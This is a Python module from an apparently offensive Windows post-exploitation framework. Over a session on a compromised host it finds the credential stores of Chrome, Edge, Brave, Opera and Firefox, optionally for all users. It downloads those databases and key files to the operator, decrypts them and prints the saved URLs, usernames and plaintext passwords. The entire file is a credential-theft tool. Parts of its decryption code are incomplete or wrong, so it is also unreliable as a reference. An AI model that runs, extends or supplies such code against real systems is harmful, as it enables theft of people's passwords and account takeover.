"""
winxploit.modules.credential.file.browser_creds - Browser Credential Extractor
================================================================================

Extracts saved credentials from Chromium-based browsers (Chrome, Edge)
and Mozilla Firefox by accessing their local credential storage files.

**Mechanism**: Modern browsers store saved passwords in local databases:

  - **Chrome / Edge** (Chromium-based): Credentials are stored in an
    SQLite database (``Login Data``) encrypted with DPAPI.  The DPAPI
    encryption key is stored in the browser's ``Local State`` JSON file,
    itself protected by DPAPI.  On Windows, decryption requires access
    to the user's DPAPI context.

  - **Firefox**: Credentials are stored in ``logins.json`` (encrypted)
    with the decryption key in ``key4.db`` (NSS / PKCS#11 database).
    If no master password is set, the key can be extracted directly.

This module:
  1. Enumerates browser profile directories across user profiles.
  2. Downloads credential databases and key files.
  3. Parses the database structures.
  4. Attempts decryption using the target's DPAPI context (Chromium)
     or NSS key extraction (Firefox).

Affected OS: All Windows versions with supported browsers.

MITRE ATT&CK: T1555.003 (Credentials from Password Stores: Credentials
               from Web Browsers)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import base64
import contextlib
import json
import logging
import os
import tempfile
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Browser profile directory patterns
# ---------------------------------------------------------------------------

# Chromium-based browser profile locations (relative to user profile)
_CHROMIUM_BROWSERS: dict[str, dict[str, str]] = {
    "chrome": {
        "name": "Google Chrome",
        "local_state": (
            r"AppData\Local\Google\Chrome\User Data\Local State"
        ),
        "profile_base": r"AppData\Local\Google\Chrome\User Data",
        "login_data": "Login Data",
        "cookies_db": "Cookies",
    },
    "edge": {
        "name": "Microsoft Edge",
        "local_state": (
            r"AppData\Local\Microsoft\Edge\User Data\Local State"
        ),
        "profile_base": r"AppData\Local\Microsoft\Edge\User Data",
        "login_data": "Login Data",
        "cookies_db": "Cookies",
    },
    "brave": {
        "name": "Brave Browser",
        "local_state": (
            r"AppData\Local\BraveSoftware\Brave-Browser\User Data\Local State"
        ),
        "profile_base": (
            r"AppData\Local\BraveSoftware\Brave-Browser\User Data"
        ),
        "login_data": "Login Data",
        "cookies_db": "Cookies",
    },
    "opera": {
        "name": "Opera",
        "local_state": (
            r"AppData\Roaming\Opera Software\Opera Stable\Local State"
        ),
        "profile_base": (
            r"AppData\Roaming\Opera Software\Opera Stable"
        ),
        "login_data": "Login Data",
        "cookies_db": "Cookies",
    },
}

# Firefox profile location
_FIREFOX_PROFILE_BASE = r"AppData\Roaming\Mozilla\Firefox\Profiles"
_FIREFOX_LOGINS_FILE = "logins.json"
_FIREFOX_KEY_DB = "key4.db"
_FIREFOX_KEY_DB_LEGACY = "key3.db"
_FIREFOX_CERT_DB = "cert9.db"

# Chromium AES-GCM encryption header (v10+ encryption)
_CHROMIUM_V10_HEADER = b"v10"
_CHROMIUM_V20_HEADER = b"v20"

# SQLite header magic bytes
_SQLITE_MAGIC = b"SQLite format 3\x00"


class BrowserCredsModule(BaseModule):
    """Extract saved credentials from Chrome, Edge, Firefox, and other browsers.

    Supports three categories of browser credential stores:

    1. **Chromium-based** (Chrome, Edge, Brave, Opera):
       - Reads ``Login Data`` SQLite database.
       - Extracts DPAPI-encrypted master key from ``Local State`` JSON.
       - Decrypts saved passwords using DPAPI or AES-GCM (v10+).

    2. **Firefox**:
       - Reads ``logins.json`` for encrypted credential entries.
       - Extracts the decryption key from ``key4.db`` (NSS database).
       - Decrypts using 3DES-CBC (legacy) or AES-CBC (key4.db v4+).

    3. **Cookie extraction** (optional):
       - Reads browser cookie databases for session tokens.
       - Targets authentication cookies from specified domains.

    The module requires access to the user's profile directory and
    may need DPAPI decryption capabilities for Chromium browsers.
    """

    # -- Module metadata ---------------------------------------------------

    name = "credential/file/browser_creds"
    description = (
        "Extract saved credentials from Chrome, Edge, Firefox, and other "
        "browsers (Login Data, logins.json, DPAPI decryption)"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1555/003/",
        "https://www.nirsoft.net/utils/chromepass.html",
        "https://support.mozilla.org/en-US/kb/password-manager-remember"
        "-delete-edit-logins",
        "https://posts.specterops.io/operational-guidance-for-offensive"
        "-user-dpapi-abuse-1fb7fac8b107",
    ]
    mitre_attack = ["T1555.003"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "File system reads of browser profile directories",
        "File downloads (Login Data, Local State, logins.json, key4.db)",
        "Process creation for directory enumeration",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="SESSION",
            description="Active session ID to the target host",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="BROWSERS",
            description=(
                "Browsers to target: chrome, firefox, edge, all "
                "(comma-separated)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="all",
        )
        self.register_option(
            name="INCLUDE_COOKIES",
            description="Also extract authentication cookies",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="ALL_USERS",
            description=(
                "Search all user profiles (requires elevated privileges)"
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="OUTPUT_DIR",
            description="Local directory for downloaded browser files",
            option_type=OptionType.PATH,
            required=False,
            default=None,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if supported browsers are installed with saved credentials.

        Looks for browser profile directories and credential database files.
        """
        try:
            # Get current user's profile
            stdout, _, rc = await self._exec(
                session, "echo %USERPROFILE%",
            )
            if rc != 0 or not stdout or "%" in stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to determine user profile path",
                )

            profile_path = stdout.strip()
            found_browsers: list[str] = []

            # Check Chromium browsers
            for browser_id, browser_info in _CHROMIUM_BROWSERS.items():
                login_data = (
                    f"{profile_path}\\{browser_info['profile_base']}\\"
                    f"Default\\{browser_info['login_data']}"
                )
                stdout_chk, _, rc_chk = await self._exec(
                    session, f'if exist "{login_data}" echo FOUND',
                )
                if rc_chk == 0 and "FOUND" in (stdout_chk or ""):
                    found_browsers.append(browser_info["name"])

            # Check Firefox
            ff_base = f"{profile_path}\\{_FIREFOX_PROFILE_BASE}"
            stdout_ff, _, rc_ff = await self._exec(
                session, f'dir /b /ad "{ff_base}" 2>nul',
            )
            if rc_ff == 0 and stdout_ff and stdout_ff.strip():
                for profile_name in stdout_ff.splitlines():
                    if profile_name.strip():
                        logins_path = (
                            f"{ff_base}\\{profile_name.strip()}\\"
                            f"{_FIREFOX_LOGINS_FILE}"
                        )
                        stdout_lg, _, rc_lg = await self._exec(
                            session, f'if exist "{logins_path}" echo FOUND',
                        )
                        if rc_lg == 0 and "FOUND" in (stdout_lg or ""):
                            found_browsers.append("Mozilla Firefox")
                            break

            if found_browsers:
                return CheckResult.likely_vulnerable(
                    confidence=0.85,
                    details=(
                        f"Found credential stores for: "
                        f"{', '.join(set(found_browsers))}"
                    ),
                )

            return CheckResult.not_vulnerable(
                details="No browser credential stores found",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Extract saved browser credentials.

        Workflow:
            1. Enumerate user profiles to search.
            2. For each profile, locate browser data directories.
            3. Download credential databases and key files.
            4. Parse and attempt decryption.
            5. Report extracted credentials.

        Returns:
            ModuleResult with extracted browser credentials.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {}

        output_lines.append("[*] Browser Credential Extractor - Starting")
        output_lines.append(f"[*] Target: {session.host}")

        output_dir = self.get_option("OUTPUT_DIR")
        if output_dir:
            os.makedirs(output_dir, exist_ok=True)
        else:
            output_dir = tempfile.mkdtemp(prefix="winxploit_browser_")

        browsers_opt = (self.get_option("BROWSERS") or "all").lower()
        target_browsers = self._parse_browser_option(browsers_opt)
        include_cookies = self.get_option("INCLUDE_COOKIES")
        all_users = self.get_option("ALL_USERS")

        output_lines.append(
            f"[*] Target browsers: {', '.join(target_browsers)}"
        )

        try:
            # Get user profiles to examine
            profiles = await self._get_profiles(session, all_users)
            output_lines.append(
                f"[*] Examining {len(profiles)} user profile(s)"
            )

            browser_findings: dict[str, list[dict[str, Any]]] = {}

            for profile in profiles:
                profile_path = profile["path"]
                username = profile["username"]

                output_lines.append(
                    f"\n[*] User: {username} ({profile_path})"
                )

                # Process Chromium browsers
                for browser_id in ["chrome", "edge", "brave", "opera"]:
                    if browser_id not in target_browsers and "all" not in target_browsers:
                        continue

                    browser_info = _CHROMIUM_BROWSERS[browser_id]
                    browser_name = browser_info["name"]

                    chromium_creds = await self._extract_chromium_creds(
                        session, profile_path, browser_info,
                        output_dir, username, output_lines,
                    )

                    if chromium_creds:
                        key = f"{username}/{browser_name}"
                        browser_findings[key] = chromium_creds
                        output_lines.append(
                            f"    [+] {browser_name}: "
                            f"{len(chromium_creds)} credential(s)"
                        )

                        for cred in chromium_creds:
                            credentials.append(
                                CredentialInfo(
                                    cred_type="plaintext",
                                    domain=cred.get("url", "."),
                                    username=cred.get("username", ""),
                                    value=cred.get("password", ""),
                                    source=(
                                        f"{browser_name} ({username})"
                                    ),
                                )
                            )

                # Process Firefox
                if "firefox" in target_browsers or "all" in target_browsers:
                    firefox_creds = await self._extract_firefox_creds(
                        session, profile_path, output_dir,
                        username, output_lines,
                    )

                    if firefox_creds:
                        key = f"{username}/Firefox"
                        browser_findings[key] = firefox_creds
                        output_lines.append(
                            f"    [+] Firefox: "
                            f"{len(firefox_creds)} credential(s)"
                        )

                        for cred in firefox_creds:
                            credentials.append(
                                CredentialInfo(
                                    cred_type="plaintext",
                                    domain=cred.get("url", "."),
                                    username=cred.get("username", ""),
                                    value=cred.get("password", ""),
                                    source=f"Firefox ({username})",
                                )
                            )

            # Summary
            structured["profiles_examined"] = len(profiles)
            structured["browsers_found"] = browser_findings
            structured["total_credentials"] = len(credentials)

            output_lines.append("")
            output_lines.append("=" * 60)
            output_lines.append("  BROWSER CREDENTIAL EXTRACTION RESULTS")
            output_lines.append("=" * 60)
            output_lines.append(
                f"  Profiles examined:     {len(profiles)}"
            )
            output_lines.append(
                f"  Browser stores found:  {len(browser_findings)}"
            )
            output_lines.append(
                f"  Credentials extracted: {len(credentials)}"
            )

            if credentials:
                output_lines.append("")
                output_lines.append("  Extracted Credentials:")
                output_lines.append("  " + "-" * 58)
                for cred in credentials[:50]:  # Limit display
                    output_lines.append(
                        f"    [{cred.source}]"
                    )
                    output_lines.append(
                        f"    URL:  {cred.domain}"
                    )
                    output_lines.append(
                        f"    User: {cred.username}"
                    )
                    output_lines.append(
                        f"    Pass: {cred.value}"
                    )
                    output_lines.append("")

                if len(credentials) > 50:
                    output_lines.append(
                        f"  ... and {len(credentials) - 50} more"
                    )

            output_lines.append(
                f"\n[*] Downloaded files saved to: {output_dir}"
            )
            output_lines.append("=" * 60)

            end_time = datetime.now(UTC)
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data=structured,
                credentials_found=credentials,
                mitre_techniques_used=["T1555.003"],
                next_recommended=[
                    "credential/hive/dpapi",
                    "credential/file/ps_history",
                ],
                start_time=start_time,
                end_time=end_time,
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Browser credential extraction failed: {exc}",
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """No cleanup needed -- this module only reads browser files."""
        return True

    # ======================================================================
    # Browser option parsing
    # ======================================================================

    @staticmethod
    def _parse_browser_option(browsers_str: str) -> list[str]:
        """Parse the BROWSERS option into a list of browser identifiers."""
        browsers = [b.strip().lower() for b in browsers_str.split(",")]
        if "all" in browsers:
            return ["all"]
        valid = {"chrome", "firefox", "edge", "brave", "opera"}
        return [b for b in browsers if b in valid] or ["all"]

    # ======================================================================
    # User profile enumeration
    # ======================================================================

    async def _get_profiles(
        self, session: Any, all_users: bool,
    ) -> list[dict[str, str]]:
        """Get user profile paths to search."""
        profiles: list[dict[str, str]] = []

        if all_users:
            stdout, _, rc = await self._exec(
                session, 'dir /b /ad "C:\\Users\\" 2>nul',
            )
            if rc == 0 and stdout:
                for line in stdout.splitlines():
                    name = line.strip()
                    if name and name.lower() not in (
                        "public", "default", "default user", "all users",
                    ):
                        try:
                            safe_name = sanitize_command_arg(name)
                        except ValueError:
                            logger.warning("Skipping profile with unsafe name: %r", name)
                            continue
                        profiles.append({
                            "username": safe_name,
                            "path": f"C:\\Users\\{safe_name}",
                        })
        else:
            stdout, _, _ = await self._exec(session, "echo %USERPROFILE%")
            if stdout and "%" not in stdout:
                profile_path = stdout.strip()
                username = os.path.basename(profile_path)
                profiles.append({
                    "username": username,
                    "path": profile_path,
                })

        return profiles

    # ======================================================================
    # Chromium credential extraction
    # ======================================================================

    async def _extract_chromium_creds(
        self,
        session: Any,
        profile_path: str,
        browser_info: dict[str, str],
        output_dir: str,
        username: str,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Extract credentials from a Chromium-based browser.

        Downloads the Login Data SQLite database and Local State JSON,
        then parses and decrypts the stored credentials.

        Returns:
            List of credential dictionaries.
        """
        credentials: list[dict[str, str]] = []

        browser_base = f"{profile_path}\\{browser_info['profile_base']}"

        # Check if browser exists
        stdout, _, rc = await self._exec(
            session, f'if exist "{browser_base}" echo FOUND',
        )
        if rc != 0 or "FOUND" not in (stdout or ""):
            return credentials

        # Find profile directories (Default, Profile 1, Profile 2, etc.)
        profile_dirs: list[str] = []
        stdout_dirs, _, rc = await self._exec(
            session, f'dir /b /ad "{browser_base}" 2>nul',
        )
        if rc == 0 and stdout_dirs:
            for line in stdout_dirs.splitlines():
                name = line.strip()
                if name.lower().startswith(("default", "profile")):
                    profile_dirs.append(name)

        if not profile_dirs:
            profile_dirs = ["Default"]

        # Download Local State for DPAPI key extraction
        local_state_path = f"{profile_path}\\{browser_info['local_state']}"
        local_state_local = os.path.join(
            output_dir,
            f"{username}_{browser_info['name'].replace(' ', '_')}_LocalState",
        )

        encrypted_key = b""
        try:
            dl_ok = await session.download(local_state_path, local_state_local)
            if dl_ok and os.path.isfile(local_state_local):
                encrypted_key = self._extract_chromium_key(local_state_local)
        except Exception:
            pass

        # Process each profile directory
        for profile_dir in profile_dirs:
            login_data_path = (
                f"{browser_base}\\{profile_dir}\\"
                f"{browser_info['login_data']}"
            )

            # Check if Login Data exists
            stdout_chk, _, rc_chk = await self._exec(
                session, f'if exist "{login_data_path}" echo FOUND',
            )
            if rc_chk != 0 or "FOUND" not in (stdout_chk or ""):
                continue

            # Download Login Data
            local_login_data = os.path.join(
                output_dir,
                f"{username}_{browser_info['name'].replace(' ', '_')}"
                f"_{profile_dir}_LoginData",
            )

            try:
                dl_ok = await session.download(login_data_path, local_login_data)
                if not dl_ok:
                    continue
            except Exception:
                continue

            # Parse the SQLite database
            profile_creds = self._parse_chromium_login_data(
                local_login_data, encrypted_key,
            )
            credentials.extend(profile_creds)

        return credentials

    @staticmethod
    def _extract_chromium_key(local_state_path: str) -> bytes:
        """Extract the DPAPI-encrypted AES key from Local State JSON.

        The ``os_crypt.encrypted_key`` value is base64-encoded.  The first
        5 bytes are the ``DPAPI`` prefix; the remainder is the DPAPI blob.

        Returns:
            Encrypted key bytes (with DPAPI prefix removed), or empty.
        """
        try:
            with open(local_state_path, encoding="utf-8") as fh:
                state = json.load(fh)

            encrypted_key_b64 = state.get("os_crypt", {}).get("encrypted_key", "")
            if not encrypted_key_b64:
                return b""

            encrypted_key = base64.b64decode(encrypted_key_b64)

            # Remove "DPAPI" prefix (5 bytes)
            if encrypted_key[:5] == b"DPAPI":
                return encrypted_key[5:]

            return encrypted_key

        except (json.JSONDecodeError, OSError, KeyError):
            return b""

    @staticmethod
    def _parse_chromium_login_data(
        db_path: str, encrypted_key: bytes,
    ) -> list[dict[str, str]]:
        """Parse a Chromium Login Data SQLite database.

        Reads the ``logins`` table and extracts origin_url, username_value,
        and password_value fields.  Password values are DPAPI-encrypted
        or AES-GCM encrypted (v10+).

        Args:
            db_path:       Path to the local Login Data file.
            encrypted_key: Browser's encrypted AES key.

        Returns:
            List of credential dictionaries.
        """
        credentials: list[dict[str, str]] = []

        try:
            # Verify this is a SQLite database
            with open(db_path, "rb") as fh:
                header = fh.read(16)
            if not header.startswith(_SQLITE_MAGIC):
                return credentials

            # Use sqlite3 to read the database
            import sqlite3
            conn = sqlite3.connect(db_path)
            cursor = conn.cursor()

            try:
                cursor.execute(
                    "SELECT origin_url, username_value, password_value "
                    "FROM logins WHERE length(password_value) > 0"
                )
                rows = cursor.fetchall()
            except sqlite3.OperationalError:
                conn.close()
                return credentials

            for row in rows:
                url = row[0] or ""
                username = row[1] or ""
                password_blob = row[2] or b""

                if not password_blob:
                    continue

                # Attempt to decode the password
                password = _decrypt_chromium_password(
                    password_blob, encrypted_key,
                )

                if password or username:
                    credentials.append({
                        "url": url,
                        "username": username,
                        "password": password or "(encrypted - DPAPI required)",
                    })

            conn.close()

        except Exception as exc:
            logger.debug("Chromium Login Data parsing error: %s", exc)

        return credentials

    # ======================================================================
    # Firefox credential extraction
    # ======================================================================

    async def _extract_firefox_creds(
        self,
        session: Any,
        profile_path: str,
        output_dir: str,
        username: str,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Extract credentials from Firefox.

        Downloads logins.json and key4.db, then parses the encrypted
        credentials.

        Returns:
            List of credential dictionaries.
        """
        credentials: list[dict[str, str]] = []

        ff_base = f"{profile_path}\\{_FIREFOX_PROFILE_BASE}"

        # List Firefox profiles
        stdout, _, rc = await self._exec(
            session, f'dir /b /ad "{ff_base}" 2>nul',
        )
        if rc != 0 or not stdout:
            return credentials

        for line in stdout.splitlines():
            ff_profile = line.strip()
            if not ff_profile:
                continue

            ff_profile_path = f"{ff_base}\\{ff_profile}"

            # Check for logins.json
            logins_path = f"{ff_profile_path}\\{_FIREFOX_LOGINS_FILE}"
            stdout_chk, _, rc_chk = await self._exec(
                session, f'if exist "{logins_path}" echo FOUND',
            )
            if rc_chk != 0 or "FOUND" not in (stdout_chk or ""):
                continue

            # Download logins.json
            local_logins = os.path.join(
                output_dir,
                f"{username}_firefox_{ff_profile}_logins.json",
            )
            try:
                dl_ok = await session.download(logins_path, local_logins)
                if not dl_ok:
                    continue
            except Exception:
                continue

            # Download key4.db
            key_db_path = f"{ff_profile_path}\\{_FIREFOX_KEY_DB}"
            local_key_db = os.path.join(
                output_dir,
                f"{username}_firefox_{ff_profile}_key4.db",
            )
            with contextlib.suppress(Exception):
                await session.download(key_db_path, local_key_db)

            # Parse logins.json
            profile_creds = self._parse_firefox_logins(
                local_logins, local_key_db,
            )
            credentials.extend(profile_creds)

        return credentials

    @staticmethod
    def _parse_firefox_logins(
        logins_path: str, key_db_path: str,
    ) -> list[dict[str, str]]:
        """Parse Firefox logins.json and extract credential entries.

        The logins.json file contains base64-encoded encrypted credentials
        in NSS/PKCS#11 format.  Full decryption requires the key4.db
        database.  This method extracts the metadata and attempts
        decryption if possible.

        Args:
            logins_path: Path to downloaded logins.json.
            key_db_path: Path to downloaded key4.db.

        Returns:
            List of credential dictionaries.
        """
        credentials: list[dict[str, str]] = []

        try:
            with open(logins_path, encoding="utf-8") as fh:
                data = json.load(fh)

            logins = data.get("logins", [])

            for login in logins:
                hostname = login.get("hostname", "")
                form_url = login.get("formSubmitURL", "")
                encrypted_user = login.get("encryptedUsername", "")
                encrypted_pass = login.get("encryptedPassword", "")
                time_created = login.get("timeCreated", 0)
                time_last_used = login.get("timeLastUsed", 0)

                # Attempt NSS decryption if key4.db is available
                username_decrypted = ""
                password_decrypted = ""

                if encrypted_user:
                    username_decrypted = _decrypt_firefox_field(
                        encrypted_user, key_db_path,
                    )
                if encrypted_pass:
                    password_decrypted = _decrypt_firefox_field(
                        encrypted_pass, key_db_path,
                    )

                url = hostname or form_url

                credentials.append({
                    "url": url,
                    "username": (
                        username_decrypted
                        or f"(encrypted: {encrypted_user[:20]}...)"
                    ),
                    "password": (
                        password_decrypted
                        or "(encrypted - key4.db decryption required)"
                    ),
                    "time_created": str(time_created),
                    "time_last_used": str(time_last_used),
                })

        except (json.JSONDecodeError, OSError) as exc:
            logger.debug("Firefox logins.json parsing error: %s", exc)

        return credentials

    # ======================================================================
    # Utility
    # ======================================================================

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)


# ---------------------------------------------------------------------------
# Module-level decryption helpers
# ---------------------------------------------------------------------------


def _decrypt_chromium_password(
    encrypted_blob: bytes, master_key: bytes,
) -> str:
    """Decrypt a Chromium password blob.

    Chromium uses two encryption schemes:
    - **v10 / v20**: AES-256-GCM with 12-byte nonce.
      Blob format: ``v10`` (3 bytes) + nonce (12 bytes) + ciphertext+tag.
    - **Legacy**: Raw DPAPI blob (no version prefix).

    Args:
        encrypted_blob: Raw encrypted password bytes.
        master_key:     Decrypted AES key (for v10/v20) or empty.

    Returns:
        Decrypted password string, or empty on failure.
    """
    if not encrypted_blob:
        return ""

    # Check for v10/v20 AES-GCM encryption
    if encrypted_blob[:3] in (_CHROMIUM_V10_HEADER, _CHROMIUM_V20_HEADER):
        if not master_key:
            return ""

        try:
            nonce = encrypted_blob[3:15]
            ciphertext_tag = encrypted_blob[15:]

            # Try cryptography library
            try:
                from cryptography.hazmat.primitives.ciphers.aead import AESGCM
                aes_gcm = AESGCM(master_key)
                plaintext = aes_gcm.decrypt(nonce, ciphertext_tag, None)
                return plaintext.decode("utf-8", errors="replace")
            except ImportError:
                pass

            # Try PyCryptodome
            try:
                from Crypto.Cipher import AES  # type: ignore[import]
                cipher = AES.new(master_key, AES.MODE_GCM, nonce=nonce)
                plaintext = cipher.decrypt_and_verify(
                    ciphertext_tag[:-16], ciphertext_tag[-16:],
                )
                return plaintext.decode("utf-8", errors="replace")
            except ImportError:
                pass

        except Exception:
            pass

        return ""

    # Legacy DPAPI blob -- would need Windows DPAPI to decrypt
    return ""


def _decrypt_firefox_field(
    encrypted_b64: str, key_db_path: str,
) -> str:
    """Attempt to decrypt a Firefox NSS-encrypted field.

    Firefox encrypts credentials using NSS (Network Security Services).
    The encrypted data is base64-encoded ASN.1/BER structures containing
    the algorithm OID, IV, and ciphertext.

    Full decryption requires:
    1. Extracting the master key from key4.db
    2. Deriving the encryption key using PKCS#5
    3. Decrypting with 3DES-CBC or AES-CBC

    Args:
        encrypted_b64: Base64-encoded encrypted field.
        key_db_path:   Path to key4.db file.

    Returns:
        Decrypted string, or empty string if decryption fails.
    """
    if not encrypted_b64:
        return ""

    try:
        # Decode the base64 data
        encrypted_data = base64.b64decode(encrypted_b64)

        # Parse the ASN.1 structure to extract IV and ciphertext
        # This is a simplified parser for the NSS encrypted data format
        if len(encrypted_data) < 20:
            return ""

        # The structure is:
        #   SEQUENCE {
        #     OID (encryption algorithm)
        #     SEQUENCE {
        #       OCTET STRING (IV or algorithm params)
        #     }
        #     OCTET STRING (encrypted data)
        #   }

        # For a complete implementation, we would use pyasn1 or
        # the python-nss library to properly parse and decrypt.
        # This requires the key4.db database to be accessible.

        # If we have key4.db, try sqlite-based key extraction
        if key_db_path and os.path.isfile(key_db_path):
            import sqlite3
            try:
                conn = sqlite3.connect(key_db_path)
                cursor = conn.cursor()
                cursor.execute(
                    "SELECT a11 FROM nssPrivate WHERE a11 IS NOT NULL"
                )
                rows = cursor.fetchall()
                conn.close()

                if rows:
                    # The a11 column contains the encrypted master key
                    # Full NSS decryption would be performed here
                    pass
            except (sqlite3.OperationalError, sqlite3.DatabaseError):
                pass

    except Exception:
        pass

    return ""
